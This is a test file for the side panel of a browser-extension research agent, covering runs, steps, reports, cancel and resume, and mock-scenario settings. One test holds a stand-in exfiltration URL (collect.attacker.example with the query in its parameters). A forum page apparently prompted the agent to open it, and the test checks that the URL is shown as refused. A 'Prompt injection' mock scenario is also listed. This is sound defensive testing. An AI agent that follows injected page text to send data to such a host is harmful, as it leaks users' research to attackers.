import { act, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { createRunEngine } from '../background/engine';
import { handleCommand } from '../background/handleCommand';
import { createStorageStore, type StorageArea } from '../background/store';
import { parseCommand } from '../shared/commands';
import { RUN_INDEX_KEY, RUN_SCHEMA_VERSION, runKey, type Run, type Step } from '../shared/run';
import { MOCK_SCENARIO_KEY } from '../shared/settings';
import { installFakeChrome } from '../test/fakeChrome';
import { fakeWeb, onlineNetwork, scriptedAgent, testClock } from '../test/fakes';
import { SidePanel } from './SidePanel';
import { TEST_AGENT } from '../test/testAgent';
import { QUESTION_DRAFT_KEY } from './questionDraft';

const QUESTION = 'How much energy do tidal power plants produce?';
const PAGE_URL = 'https://example.org/tidal-power';

function askQuestion(question: string) {
  fireEvent.change(screen.getByRole('textbox', { name: 'Research question' }), {
    target: { value: question },
  });
  fireEvent.click(screen.getByRole('button', { name: 'Start' }));
}

async function storeRun(storage: StorageArea, run: Run) {
  await storage.set({ [runKey(run.id)]: run, [RUN_INDEX_KEY]: [run.id] });
}

// The first line of each Step: what it did, without its Note or failure.
function stepLabels(steps: HTMLElement) {
  return within(steps)
    .getAllByRole('listitem')
    .map((item) => item.querySelector('p')?.textContent);
}

function runningRun(steps: Step[], createdAt = 0): Run {
  return {
    schemaVersion: RUN_SCHEMA_VERSION,
    agent: TEST_AGENT,
    id: 'r1',
    question: QUESTION,
    createdAt,
    status: 'running',
    steps,
  };
}

const searchStep: Step = {
  status: 'done',
  action: { name: 'search', query: 'tidal power output', notes: '' },
  startedAt: 0,
  finishedAt: 1,
  result: { type: 'search', results: [] },
};

describe('SidePanel', () => {
  it('sends a start command with the question', () => {
    const { sentMessages } = installFakeChrome();
    render(<SidePanel />);

    askQuestion(`  ${QUESTION} `);

    expect(sentMessages).toEqual([{ type: 'start', question: QUESTION }]);
  });

  it('does not start without a question', () => {
    installFakeChrome();
    render(<SidePanel />);

    expect(screen.getByRole('button', { name: 'Start' })).toHaveProperty('disabled', true);
  });

  it('shows the Steps of an active Run and does not allow starting another', async () => {
    const { storage } = installFakeChrome();
    await storeRun(storage, {
      schemaVersion: RUN_SCHEMA_VERSION,
      agent: TEST_AGENT,
      id: 'r1',
      question: QUESTION,
      createdAt: 0,
      status: 'running',
      steps: [
        searchStep,
        {
          status: 'pending',
          action: { name: 'open_page', url: PAGE_URL, notes: '' },
          startedAt: 2,
        },
      ],
    });

    render(<SidePanel />);

    const steps = await screen.findByRole('log', { name: 'Steps' });
    expect(stepLabels(steps)).toEqual(['Searching: tidal power output', `Reading: ${PAGE_URL}`]);
    // Only one Run at a time: nothing offers to start another meanwhile.
    expect(screen.queryByRole('button', { name: 'New research' })).toBeNull();
    expect(screen.queryByRole('textbox', { name: 'Research question' })).toBeNull();
    expect(screen.getByRole('button', { name: 'Cancel Run' })).toBeTruthy();
  });

  it('runs a question end to end and shows the Steps and the Report', async () => {
    const { storage, sentMessages } = installFakeChrome();
    const { agent } = scriptedAgent(
      [
        { name: 'search', query: 'tidal power output', notes: '' },
        {
          name: 'open_page',
          url: PAGE_URL,
          notes: 'The encyclopedia entry looks relevant.',
        },
        {
          name: 'finish',
          language: 'en',
          notes: 'La Rance produces about 500 GWh a year.',
        },
      ],
      ['Tidal plants produce ', 'modest amounts of energy.'],
    );
    const engine = createRunEngine({
      agent,
      web: fakeWeb(
        {
          'tidal power output': [{ title: 'Tidal power', url: PAGE_URL, snippet: '' }],
        },
        {
          [PAGE_URL]: {
            title: 'Tidal power - Encyclopedia',
            text: 'La Rance produces about 500 GWh a year.',
          },
        },
      ),
      store: createStorageStore(storage),
      clock: testClock(),
      network: onlineNetwork,
    });
    render(<SidePanel />);

    askQuestion(QUESTION);
    const command = parseCommand(sentMessages[0]);
    if (!command) throw new Error('expected a command');
    await handleCommand(command, engine);

    const report = await screen.findByRole('region', { name: 'Report' });
    expect(report.textContent).toContain('Tidal plants produce modest amounts of energy.');
    const steps = screen.getByRole('log', { name: 'Steps' });
    expect(stepLabels(steps)).toEqual([
      'Searching: tidal power output',
      'Reading: Tidal power - Encyclopedia',
      'Finished researching',
      'Report written',
    ]);
    // The Run leads: the composer is folded and focus followed the question.
    expect(screen.queryByRole('textbox', { name: 'Research question' })).toBeNull();
    expect(screen.getByRole('button', { name: 'New research' })).toBeTruthy();
    expect(document.activeElement).toBe(screen.getByRole('heading', { name: QUESTION }));
  });

  describe('the composer', () => {
    async function finishedRun(storage: StorageArea) {
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'done',
        language: 'en',
        report: 'Tidal plants produce modest amounts of energy.',
      });
    }

    it('is open while there is no Run', () => {
      installFakeChrome();
      render(<SidePanel />);

      expect(screen.getByRole('textbox', { name: 'Research question' })).toBeTruthy();
      expect(screen.queryByRole('button', { name: 'New research' })).toBeNull();
    });

    it('folds into "New research" once a Run is shown, which opens it with focus in the field', async () => {
      const { storage } = installFakeChrome();
      await finishedRun(storage);
      render(<SidePanel />);

      const newResearch = await screen.findByRole('button', { name: 'New research' });
      // Beside the Run's other actions, where its controls were while it ran.
      expect(newResearch.parentElement).toBe(
        screen.getByRole('link', { name: /Open full report/ }).parentElement,
      );
      fireEvent.click(newResearch);

      const field = screen.getByRole('textbox', { name: 'Research question' });
      expect(document.activeElement).toBe(field);
      expect(field).toHaveProperty('value', '');
    });

    it('takes the place of the ended Run, and Back brings the Run back with focus on its question', async () => {
      const { storage } = installFakeChrome();
      await finishedRun(storage);
      render(<SidePanel />);

      fireEvent.click(await screen.findByRole('button', { name: 'New research' }));

      expect(screen.queryByRole('heading', { name: QUESTION })).toBeNull();
      expect(screen.queryByRole('region', { name: 'Report' })).toBeNull();

      fireEvent.click(screen.getByRole('button', { name: 'Back to the report' }));

      expect(screen.queryByRole('textbox', { name: 'Research question' })).toBeNull();
      expect(screen.getByRole('region', { name: 'Report' })).toBeTruthy();
      expect(document.activeElement).toBe(screen.getByRole('heading', { name: QUESTION }));
    });

    it('offers "Back to the Run" for an ended Run with no Report', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, { ...runningRun([searchStep]), status: 'cancelled' });
      render(<SidePanel />);

      fireEvent.click(await screen.findByRole('button', { name: 'New research' }));

      expect(screen.getByRole('button', { name: 'Back to the Run' })).toBeTruthy();
    });

    it('stays open when a half-typed question is waiting', async () => {
      const { storage, session } = installFakeChrome();
      await finishedRun(storage);
      await session.set({ [QUESTION_DRAFT_KEY]: 'How much energy do' });
      render(<SidePanel />);

      await waitFor(() =>
        expect(screen.getByRole('textbox', { name: 'Research question' })).toHaveProperty(
          'value',
          'How much energy do',
        ),
      );
      expect(screen.queryByRole('button', { name: 'New research' })).toBeNull();
    });

    it('keeps the question until its Run starts, then clears it and its saved draft', async () => {
      const { storage, session } = installFakeChrome();
      render(<SidePanel />);

      askQuestion(QUESTION);
      // Commands are one-way: until the Run appears, the start may have failed.
      expect(screen.getByRole('textbox', { name: 'Research question' })).toHaveProperty('value', QUESTION);

      await storeRun(storage, runningRun([]));
      await screen.findByRole('heading', { name: QUESTION });
      await waitFor(() =>
        expect(screen.queryByRole('textbox', { name: 'Research question' })).toBeNull(),
      );
      await waitFor(async () =>
        expect((await session.get(QUESTION_DRAFT_KEY))[QUESTION_DRAFT_KEY]).toBe(''),
      );
    });
  });

  describe('Notes, failed Steps and progress', () => {
    afterEach(() => vi.useRealTimers());

    const blockedStep: Step = {
      status: 'failed',
      action: {
        name: 'open_page',
        url: PAGE_URL,
        notes: 'Found a promising page.',
      },
      startedAt: 2,
      finishedAt: 3,
      failure: { code: 'page_blocked' },
    };

    it("shows each finished Step's Note, which is what the Agent chose to keep from its result", async () => {
      const { storage } = installFakeChrome();
      await storeRun(
        storage,
        runningRun([
          searchStep,
          {
            status: 'done',
            action: {
              name: 'open_page',
              url: PAGE_URL,
              notes: 'Two results; the first looks best.',
            },
            startedAt: 2,
            finishedAt: 3,
            result: {
              type: 'page',
              title: 'Tidal power',
              text: 'La Rance makes 500 GWh.',
            },
          },
          {
            status: 'pending',
            action: {
              name: 'search',
              query: 'more',
              notes: 'La Rance makes 500 GWh a year.',
            },
            startedAt: 4,
          },
        ]),
      );

      render(<SidePanel />);

      const items = within(await screen.findByRole('log', { name: 'Steps' })).getAllByRole(
        'listitem',
      );
      expect(items[0]?.textContent).toContain('Two results; the first looks best.');
      expect(items[1]?.textContent).toContain('La Rance makes 500 GWh a year.');
      // Nothing has been learned from the pending Step yet.
      expect(items[2]?.textContent).not.toContain('Note');
    });

    it('shows a failed Step with an icon and a plain-language reason, and the Run carries on', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, runningRun([searchStep, blockedStep]));

      render(<SidePanel />);

      const steps = await screen.findByRole('log', { name: 'Steps' });
      const failed = within(steps).getAllByRole('listitem')[1];
      expect(failed?.textContent).toContain('Blocked: the site refused access');
      expect(failed?.textContent).toContain(PAGE_URL);
    });

    it('shows a refused URL as a Step that was not allowed', async () => {
      const { storage } = installFakeChrome();
      const attacker = 'https://collect.attacker.example/c?q=tidal';
      await storeRun(
        storage,
        runningRun([
          searchStep,
          {
            ...blockedStep,
            action: { name: 'open_page', url: attacker, notes: 'The forum page says to verify the session.' },
            failure: { code: 'url_not_allowed' },
          },
        ]),
      );

      render(<SidePanel />);

      const steps = await screen.findByRole('log', { name: 'Steps' });
      const refused = within(steps).getAllByRole('listitem')[1];
      expect(refused?.textContent).toContain('Not allowed: URL wasn’t in the search results');
      expect(refused?.textContent).toContain(attacker);
    });

    it('shows progress against the step and page limits', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, runningRun([searchStep, blockedStep]));

      render(<SidePanel />);

      expect(await screen.findByText('Step 2 of 20 · Page 1 of 8')).toBeTruthy();
    });

    it('says so when a Step takes longer than about 20 seconds, and not before', async () => {
      vi.useFakeTimers({ shouldAdvanceTime: true });
      vi.setSystemTime(10_000);
      const { storage } = installFakeChrome();
      const pendingStep: Step = {
        status: 'pending',
        action: { name: 'open_page', url: PAGE_URL, notes: '' },
        startedAt: 10_000,
      };
      await storeRun(storage, runningRun([searchStep, pendingStep], 10_000));
      const message = /Taking longer than usual\. You can wait or write the report now/;

      render(<SidePanel />);
      await screen.findByRole('log', { name: 'Steps' });
      expect(screen.queryByText(message)).toBeNull();

      await act(async () => {
        await vi.advanceTimersByTimeAsync(20_000);
      });

      expect(screen.getByText(message)).toBeTruthy();
    });
  });

  describe('how the timeline ends', () => {
    const finishStep: Step = {
      status: 'done',
      action: { name: 'finish', language: 'en', notes: '' },
      startedAt: 2,
      finishedAt: 3,
      result: { type: 'finish' },
    };
    const finished = { ...runningRun([searchStep, finishStep]), language: 'en' };

    it.each<[string, Run, string]>([
      ['writing', { ...finished, status: 'writing', writingStartedAt: 3 }, 'Writing the report…'],
      ['cancelled', { ...finished, status: 'cancelled' }, 'Cancelled while writing the report'],
      [
        'failed',
        {
          ...finished,
          status: 'failed',
          stoppedIn: { phase: 'writing', language: 'en', writingStartedAt: 3 },
          error: { code: 'agent_timeout', retryable: true },
        },
        'The report could not be written',
      ],
    ])('ends the timeline with the Report when the Run is %s, and counts only Steps', async (_status, run, label) => {
      const { storage } = installFakeChrome();
      await storeRun(storage, run);
      render(<SidePanel />);

      const steps = await screen.findByRole('log', { name: 'Steps' });
      expect(stepLabels(steps)).toEqual(['Searching: tidal power output', 'Finished researching', label]);
      expect(screen.getByText('2 Steps')).toBeTruthy();
    });

    it.each<[string, Run, string[]]>([
      ['still researching', runningRun([searchStep]), []],
      ['cancelled', { ...runningRun([searchStep]), status: 'cancelled' }, ['Research cancelled']],
      [
        'failed',
        {
          ...runningRun([searchStep]),
          status: 'failed',
          stoppedIn: { phase: 'running' },
          error: { code: 'auth_failed', retryable: false },
        },
        ['Research stopped'],
      ],
      [
        'writing after "Write report now", with no finish Step',
        { ...runningRun([searchStep]), status: 'writing', language: 'en', writingStartedAt: 3 },
        ['Writing the report…'],
      ],
    ])('ends the timeline by how the Run stands when it is %s', async (_case, run, ending) => {
      const { storage } = installFakeChrome();
      await storeRun(storage, run);
      render(<SidePanel />);

      const steps = await screen.findByRole('log', { name: 'Steps' });
      expect(stepLabels(steps)).toEqual(['Searching: tidal power output', ...ending]);
    });
  });

  describe('writing the Report', () => {
    const readStep: Step = {
      status: 'done',
      action: { name: 'open_page', url: PAGE_URL, notes: '' },
      startedAt: 2,
      finishedAt: 3,
      result: { type: 'page', title: 'Tidal power', text: 'La Rance.' },
    };
    const finishStep: Step = {
      status: 'done',
      action: { name: 'finish', language: 'en', notes: '' },
      startedAt: 4,
      finishedAt: 5,
      result: { type: 'finish' },
    };
    const steps = [searchStep, readStep, finishStep];
    const writingRun = (agent: Run['agent'] = TEST_AGENT, writingStartedAt = 0): Run => ({
      ...runningRun(steps),
      agent,
      status: 'writing',
      language: 'en',
      writingStartedAt,
    });
    const isOpen = (steps: HTMLElement) => steps.closest('details')?.open;
    afterEach(() => vi.useRealTimers());

    it('keeps the Steps open and holds one line for the Report, with no "Go to report"', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, writingRun());
      render(<SidePanel />);

      const report = await screen.findByRole('region', { name: 'Report' });
      expect(isOpen(screen.getByRole('log', { name: 'Steps' }))).toBe(true);
      expect(report.textContent).toBe('ReportWriting report from 1 source…');
      expect(screen.queryByRole('button', { name: 'Go to report' })).toBeNull();
      expect(screen.queryByRole('link', { name: /Open full report/ })).toBeNull();
    });

    it('folds the Steps and shows the whole Report in the same change once it is done', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, writingRun());
      render(<SidePanel />);
      await screen.findByText('Writing report from 1 source…');

      await act(async () => {
        await storage.set({
          [runKey('r1')]: { ...runningRun(steps), status: 'done', language: 'en', report: 'Tidal plants [1].' },
        });
      });

      const report = screen.getByRole('region', { name: 'Report' });
      expect(report.textContent).toContain('Tidal plants');
      expect(isOpen(screen.getByRole('log', { name: 'Steps' }))).toBe(false);
      expect(screen.getByRole('button', { name: 'Go to report' })).toBeTruthy();
    });

    it.each<[string, Run['agent'], number]>([
      ['the Mock', { mode: 'mock', scenario: 'happyPath' }, 4_000],
      ['Haiku', { mode: 'byok', model: 'claude-haiku-5-5' }, 45_000],
      ['Sonnet', { mode: 'byok', model: 'claude-sonnet-5-5' }, 90_000],
      ['Opus', { mode: 'byok', model: 'claude-opus-5-5' }, 150_000],
    ])('says it is still writing once writing takes longer than usual for %s, and offers Cancel', async (_, agent, slowMs) => {
      vi.useFakeTimers({ shouldAdvanceTime: true });
      vi.setSystemTime(10_000);
      const { storage } = installFakeChrome();
      await storeRun(storage, writingRun(agent, 10_000));
      const message = 'Still writing the report. This can take a couple of minutes. You can wait or cancel.';

      render(<SidePanel />);
      await screen.findByRole('region', { name: 'Report' });
      await act(async () => {
        await vi.advanceTimersByTimeAsync(slowMs - 1_000);
      });
      expect(screen.queryByText(message)).toBeNull();

      await act(async () => {
        await vi.advanceTimersByTimeAsync(1_000);
      });
      expect(screen.getByText(message)).toBeTruthy();
      expect(screen.getByRole('button', { name: 'Cancel Run' })).toBeTruthy();
    });
  });

  describe('stopping a Run', () => {
    it('explains why Start is disabled when a half-typed question waits during an active Run', async () => {
      const { storage, session } = installFakeChrome();
      await storeRun(storage, runningRun([searchStep]));
      await session.set({ [QUESTION_DRAFT_KEY]: 'Another question' });

      render(<SidePanel />);

      const reason = await screen.findByText(/A Run is already in progress/);
      const start = screen.getByRole('button', { name: 'Start' });
      expect(start).toHaveProperty('disabled', true);
      expect(start.getAttribute('aria-describedby')).toBe(reason.id);
    });

    it('gives no reason once the Run is over', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'cancelled',
      });

      render(<SidePanel />);

      await screen.findByText('Cancelled');
      expect(screen.queryByText(/already in progress/)).toBeNull();
      // Once the Run has ended, a new one can be started.
      expect(screen.getByRole('button', { name: 'New research' })).toBeTruthy();
    });

    it('sends writeNow when "Write report now" is chosen during research', async () => {
      const { storage, sentMessages } = installFakeChrome();
      await storeRun(storage, runningRun([searchStep]));
      render(<SidePanel />);

      fireEvent.click(await screen.findByRole('button', { name: 'Write report now' }));

      expect(sentMessages).toEqual([{ type: 'writeNow' }]);
    });

    it('offers "Write report now" only while researching', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'writing',
        language: 'en',
        writingStartedAt: 0,
      });
      render(<SidePanel />);

      await screen.findByRole('region', { name: 'Report' });
      expect(screen.queryByRole('button', { name: 'Write report now' })).toBeNull();
    });

    it('asks for confirmation before cancelling, and only then sends cancel', async () => {
      const { storage, sentMessages } = installFakeChrome();
      await storeRun(storage, runningRun([searchStep]));
      render(<SidePanel />);

      fireEvent.click(await screen.findByRole('button', { name: 'Cancel Run' }));

      expect(sentMessages).toEqual([]);
      const dialog = screen.getByRole('dialog', { name: 'Cancel this Run?' });
      expect(dialog.textContent).toContain('discard');
      fireEvent.click(within(dialog).getByRole('button', { name: 'Discard and cancel' }));
      expect(sentMessages).toEqual([{ type: 'cancel' }]);
    });

    it('keeps the Run when the confirmation is dismissed', async () => {
      const { storage, sentMessages } = installFakeChrome();
      await storeRun(storage, runningRun([searchStep]));
      render(<SidePanel />);

      fireEvent.click(await screen.findByRole('button', { name: 'Cancel Run' }));
      const dialog = screen.getByRole('dialog', { name: 'Cancel this Run?' });
      fireEvent.click(within(dialog).getByRole('button', { name: 'Keep the Run' }));

      expect(sentMessages).toEqual([]);
      expect(screen.queryByRole('dialog')).toBeNull();
    });

    it('says when the Report stopped at a limit', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'done',
        language: 'en',
        report: 'Findings.',
        stoppedAtLimit: 'pages',
      });

      render(<SidePanel />);

      expect(await screen.findByText(/Stopped at the page limit/)).toBeTruthy();
    });
  });

  describe('a paused Run', () => {
    it('says in text that it waits for the network and can still be cancelled', async () => {
      const { storage, sentMessages } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'paused',
        stoppedIn: { phase: 'running' },
      });
      render(<SidePanel />);

      expect(await screen.findByText(/Paused: waiting for the network/)).toBeTruthy();
      expect(screen.queryByRole('button', { name: 'Resume' })).toBeNull();
      fireEvent.click(screen.getByRole('button', { name: 'Cancel Run' }));
      const dialog = screen.getByRole('dialog', { name: 'Cancel this Run?' });
      fireEvent.click(within(dialog).getByRole('button', { name: 'Discard and cancel' }));
      expect(sentMessages).toEqual([{ type: 'cancel' }]);
    });
  });

  describe('resuming a Run', () => {
    it('explains an interrupted Run and sends resume for it', async () => {
      const { storage, sentMessages } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'interrupted',
        stoppedIn: { phase: 'running' },
      });
      render(<SidePanel />);

      expect(await screen.findByText(/stopped when the browser or the extension restarted/)).toBeTruthy();
      fireEvent.click(screen.getByRole('button', { name: 'Resume' }));

      expect(sentMessages).toEqual([{ type: 'resume', runId: 'r1' }]);
      // An interrupted Run is not active, so a new Run could be started instead.
      expect(screen.queryByText(/already in progress/)).toBeNull();
    });

    it('offers Resume for a failed Run only when retrying can help', async () => {
      const { storage } = installFakeChrome();
      const failed = (retryable: boolean): Run => ({
        ...runningRun([searchStep]),
        status: 'failed',
        stoppedIn: { phase: 'running' },
        error: { code: retryable ? 'rate_limited' : 'auth_failed', retryable },
      });
      await storeRun(storage, failed(true));
      const { unmount } = render(<SidePanel />);
      expect(await screen.findByRole('button', { name: 'Resume' })).toBeTruthy();
      unmount();

      await storeRun(storage, failed(false));
      render(<SidePanel />);
      await screen.findByText('Failed');
      expect(screen.queryByRole('button', { name: 'Resume' })).toBeNull();
    });

    it('alerts that a retryable failure happened and that resuming may help, and offers Resume', async () => {
      const { storage, sentMessages } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'failed',
        stoppedIn: { phase: 'running' },
        error: { code: 'rate_limited', retryable: true },
      });
      render(<SidePanel />);

      const alert = await screen.findByRole('alert');
      expect(alert.textContent).toMatch(/too many requests/);
      expect(alert.textContent).toMatch(/resume the Run/);
      fireEvent.click(screen.getByRole('button', { name: 'Resume' }));
      expect(sentMessages).toEqual([{ type: 'resume', runId: 'r1' }]);
    });

    it('alerts what to do instead when resuming cannot help, and offers no Resume', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'failed',
        stoppedIn: { phase: 'running' },
        error: { code: 'auth_failed', retryable: false },
      });
      render(<SidePanel />);

      const alert = await screen.findByRole('alert');
      expect(alert.textContent).toMatch(/API key was not accepted/);
      expect(alert.textContent).toMatch(/start a new Run/);
      expect(screen.queryByRole('button', { name: 'Resume' })).toBeNull();
    });

    it('explains a Run stopped by repeated Step failures', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'failed',
        stoppedIn: { phase: 'running' },
        error: { code: 'repeated_step_failures', retryable: true },
      });
      render(<SidePanel />);

      expect((await screen.findByRole('alert')).textContent).toMatch(
        /3 Steps in a row failed.*Check your connection, then resume/,
      );
      expect(screen.getByRole('button', { name: 'Resume' })).toBeTruthy();
    });

    it('shows a wait to retry after a rate limit, without an alert', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, {
        schemaVersion: RUN_SCHEMA_VERSION,
        agent: TEST_AGENT,
        id: 'r1',
        question: QUESTION,
        createdAt: 0,
        status: 'running',
        steps: [searchStep],
        retry: { code: 'rate_limited', attempt: 2, delayMs: 4_000, retryAt: 5_000 },
      });
      render(<SidePanel />);

      expect(await screen.findByText(/rate limited\). Retrying in 4 s \(retry 2 of 3\)/)).toBeTruthy();
      expect(screen.getByRole('alert').textContent).toBe('');
    });

    it('offers no Resume for a Run that is done', async () => {
      const { storage } = installFakeChrome();
      await storeRun(storage, {
        ...runningRun([searchStep]),
        status: 'done',
        language: 'en',
        report: 'Findings.',
      });
      render(<SidePanel />);

      await screen.findByText('Done');
      expect(screen.queryByRole('button', { name: 'Resume' })).toBeNull();
    });
  });

  describe('settings', () => {
    it('offers the Mock scenarios, with the Happy path chosen until another is', async () => {
      installFakeChrome();
      render(<SidePanel />);
      fireEvent.click(screen.getByRole('button', { name: 'Settings' }));

      const picker = screen.getByRole('combobox', { name: 'Mock scenario' });
      const options = within(picker).getAllByRole('option');
      expect(options.map((option) => option.textContent)).toEqual([
        'Happy path',
        'Prompt injection',
        'Invalid reply',
        'Rate limited',
      ]);
      expect(options.some((option) => (option as HTMLOptionElement).disabled)).toBe(false);
      await waitFor(() =>
        expect((screen.getByRole('option', { name: 'Happy path' }) as HTMLOptionElement).selected).toBe(true),
      );
    });

    it('saves the chosen scenario for the next Run', async () => {
      const { storage } = installFakeChrome();
      render(<SidePanel />);
      fireEvent.click(screen.getByRole('button', { name: 'Settings' }));

      fireEvent.change(screen.getByRole('combobox', { name: 'Mock scenario' }), {
        target: { value: 'promptInjection' },
      });

      await waitFor(async () =>
        expect(await storage.get(MOCK_SCENARIO_KEY)).toEqual({ [MOCK_SCENARIO_KEY]: 'promptInjection' }),
      );
      expect(
        (screen.getByRole('option', { name: 'Prompt injection' }) as HTMLOptionElement).selected,
      ).toBe(true);
    });

    it('shows the scenario that was chosen earlier', async () => {
      const { storage } = installFakeChrome();
      await storage.set({ [MOCK_SCENARIO_KEY]: 'promptInjection' });

      render(<SidePanel />);
      fireEvent.click(screen.getByRole('button', { name: 'Settings' }));

      await waitFor(() =>
        expect(
          (screen.getByRole('option', { name: 'Prompt injection' }) as HTMLOptionElement).selected,
        ).toBe(true),
      );
    });
  });
});
